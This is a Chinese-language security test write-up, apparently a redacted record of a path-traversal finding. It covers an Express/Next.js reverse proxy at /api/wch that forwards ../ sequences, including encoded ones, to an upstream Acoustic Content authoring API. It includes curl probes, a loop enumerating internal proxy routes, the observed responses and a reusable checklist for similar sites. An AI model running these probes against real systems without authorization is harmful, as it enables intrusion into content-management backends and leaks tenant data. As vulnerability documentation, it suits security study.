# Express 前缀反代 `/api/wch` 未做路径归一化 → 越出 delivery 前缀触达上游 authoring

> 通用化记录（目标与租户标识已脱敏）。适用：前端站（Next.js + Express）把同域 `/api/wch/*`
> 反代到上游 Acoustic Content（`content-<region>.content-cms.com`）的 `delivery/v1`。

## 0. 前置与环境
- 目标 HTTPS 可达，零账号 / 零 Cookie / 零 Authorization。
- 同域存在 `/api/wch/*` 反代；未匹配路径可回
  `{"service":"prod-infra-api-dispatcher","version":"...","description":"Acoustic Content, API Dispatcher Component"}`。
- 本机有 fake-ip / 企业代理时必须 `curl --noproxy '*'`。
- **必须 `--path-as-is`**：否则 curl 客户端自行消解 `../`，测不出问题。
- 上游有 Akamai/WAF，节奏 ≥2s/请求。

## 1. 一步定性：带 `../` 打 `/api/wch`

```bash
curl -sS --noproxy '*' --path-as-is -i \
  'https://<TARGET_HOST>/api/wch/../authoring/v1/content'
```

实测回显（403 是上游 Akamai 拒的，但错误页本身是证据）：

```
HTTP/1.1 403 Forbidden
Content-Type: text/html

<HTML><HEAD><TITLE>Access Denied</TITLE></HEAD><BODY><H1>Access Denied</H1>
You don't have permission to access
http://content-<region>.content-cms.com/api/<TENANT_UUID>/delivery/v1/../authoring/v1/content
on this server.</BODY></HTML>
```

**判据**：403 正文里的上游 URL 形如
`http://content-<region>.content-cms.com/api/<TENANT_UUID>/delivery/v1/../authoring/v1/content`
—— 说明 Express 层把客户端路径解码后**原样拼到 `delivery/v1/` 之后**，既没做 `..` 归一化
也没做子路径白名单，拼接结果越出了 `delivery/` 前缀，实际请求打到同租户的 `authoring` API。
错误页顺带泄露：上游主机名、租户 UUID、API 结构。

> 注意：403 ≠ 穿越失败。要看正文里是不是**拼接后的上游 URL**；若是，穿越已经成立，只是被上游 WAF 挡住。

## 2. 编码变体（证明不是"字面 `..` 拦截"）

```bash
curl -sS --noproxy '*' --path-as-is -i \
  'https://<TARGET_HOST>/api/wch/%2e%2e%2fauthoring%2fv1%2fcontent'

curl -sS --noproxy '*' --path-as-is -i \
  'https://<TARGET_HOST>/api/wch/..%2f..%2fauthoring%2fv1%2fcontent'
```

实测：仍 403（530B / 545B），错误页里的上游路径同样被拼成
`.../delivery/v1/../authoring/v1/content` —— 编码变体是先解码再拼接，说明拦截不是基于字面 `..`。

## 3. 同一 Express 层的内部代理路由（匿名，回显即成立）

```bash
for p in sucursales cajeros zonas beneficios forms cotizaciones-cambios; do
  printf '== /api/%s\n' "$p"
  curl -sS --noproxy '*' -i "https://<TARGET_HOST>/api/$p" | head -20
  echo
done
```

实测类型化回显：

```
GET /api/sucursales  -> 200 application/json
{"error":"There's an error with the response from the sucursales server. Please try again."}

GET /api/cajeros     -> 200 application/json  (同型，92B)

GET /api/forms       -> 500 application/json
{"error":"There's a problem with the forms server. Please try again."}

GET /api/beneficios  -> 200 application/json
{"codigo":500,...,"mensajeAlDesarrollador":"Error: Unexpected token u in JSON at position 0"}
```

判据：
- 响应里出现内部服务命名（`<name> server`）→ 内部聚合层服务名泄露。
- 出现 `Error: Unexpected token u in JSON at position 0` 之类 Node 原始异常 → 运行时错误原文外泄，
  可用于推断后端语言/框架与上游依赖形态。
- 这些是前端自建的内部聚合代理，**不是** Acoustic 路由；错误处理不设防，匿名可读。

## 4. 阴性边界：写面与臆测路径

```bash
curl -sS --noproxy '*' -i -X POST \
  'https://<TARGET_HOST>/api/wch/search?q=*:*&rows=0' \
  -H 'Content-Type: application/json' --data '{}'
```

实测：

```
HTTP/1.1 404 Not Found
Content-Type: application/json
{"service":"prod-infra-api-dispatcher","version":"<x.y.z>",
 "errors":[{"name":"NotFoundError",
   "message":"The path [/api/delivery/v1/search?q=*:*&rows=0] is not a valid Acoustic Content request."}]}
```

判据：`errors.message` 里是**重写后**的 `/api/delivery/v1/search`，且结果为 dispatcher 就地 404
→ POST **没有**被转发到上游，代理写面未开。`PUT` / `OPTIONS /api/wch` 同样 404 dispatcher JSON。

再补一轮常见管理路径（`admin`/`internal`/`config`/`env`/`actuator`/`health` 等 ~25 个）
全部 Next HTML 404，即可停止在这条链上继续消耗。

## 5. 影响与边界
- 已证：上游内部 URL / 租户 UUID / 上游 API 结构泄露（authoring 路径可达性）；内部代理服务命名与 Node 异常原文外泄。
- 未证：未取得任何业务数据、未越权写入；authoring 请求被 Akamai 403；写方法不转发。
- 定级 low。若上游 authoring 未挂 WAF 或 token 校验缺失，同一手法可升级为对 CMS 内容的读写——拿到目标后按此方向复核一次。

## 6. 复用 checklist
1. 先指纹：`X-Powered-By: Express` + `__NEXT_DATA__` + `/api/wch` 的 dispatcher JSON。
2. 记下 `WCH_ID`/`WCH_DOMAIN`（`__NEXT_DATA__.runtimeConfig`）→ 得到租户 UUID 与上游区域主机。
3. `--path-as-is` 打 `/api/wch/../authoring/v1/content`，看 403 正文里的拼接后 URL。
4. 枚举 `/api/<业务词>` 内部代理路由（sucursales/cajeros/zonas/beneficios/forms/cotizaciones-cambios 为同类站常见词），读服务名与异常。
5. 确认写方法不转发后再收手，别在代理写面浪费轮次。